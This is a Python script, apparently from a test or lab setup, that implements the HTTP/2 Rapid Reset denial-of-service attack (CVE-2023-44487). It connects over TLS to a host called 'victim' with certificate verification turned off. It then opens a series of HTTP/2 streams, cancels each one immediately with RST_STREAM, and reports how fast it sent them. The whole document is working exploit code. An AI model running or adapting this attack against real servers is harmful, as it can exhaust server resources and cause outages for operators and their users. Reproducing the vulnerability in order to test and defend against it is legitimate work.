#!/usr/bin/env python3
"""HTTP/2 Rapid Reset Attack generator (CVE-2023-44487).
Uses the h2 library to generate proper HTTP/2 frames.
"""
import h2.connection
import h2.events
import socket
import ssl
import sys
import time

def main():
    host = 'victim'
    port = 443
    num_streams = 50
    
    # Create SSL context that doesn't verify certificates
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    
    print(f"Connecting to {host}:{port} for {num_streams} rapid-reset streams...", flush=True)
    
    with socket.create_connection((host, port)) as sock:
        with ctx.wrap_socket(sock, server_hostname=host) as ssock:
            # Create HTTP/2 connection
            h2_conn = h2.connection.H2Connection(config=h2.config.H2Configuration(client_side=True))
            h2_conn.initiate_connection()
            
            # Send connection preface and SETTINGS
            data = h2_conn.data_to_send()
            ssock.sendall(data)
            print("Sent connection preface + SETTINGS", flush=True)
            
            # Receive SETTINGS ACK
            try:
                ssock.settimeout(3)
                while True:
                    chunk = ssock.recv(4096)
                    if not chunk:
                        break
                    events = h2_conn.receive_data(chunk)
                    for event in events:
                        print(f"Event: {type(event).__name__}", flush=True)
            except:
                pass
            
            # Generate rapid-reset streams
            print(f"Opening {num_streams} streams and immediately resetting...", flush=True)
            start = time.time()
            
            for i in range(num_streams):
                stream_id = (i * 2) + 1
                
                # Send HEADERS (request)
                headers = [
                    (':method', 'GET'),
                    (':path', '/'),
                    (':scheme', 'https'),
                    (':authority', 'localhost'),
                ]
                h2_conn.send_headers(stream_id, headers, end_stream=False)
                
                # Immediately send RST_STREAM
                h2_conn.reset_stream(stream_id, error_code=0)  # NO_ERROR
                
                # Send accumulated data
                data = h2_conn.data_to_send()
                if data:
                    ssock.sendall(data)
            
            elapsed = time.time() - start
            print(f"Sent {num_streams} rapid-reset pairs in {elapsed:.2f}s ({num_streams/elapsed:.0f}/s)", flush=True)
            
            # Send final data
            data = h2_conn.data_to_send()
            if data:
                ssock.sendall(data)
            
            time.sleep(2)
    
    print("Done", flush=True)

if __name__ == '__main__':
    main()
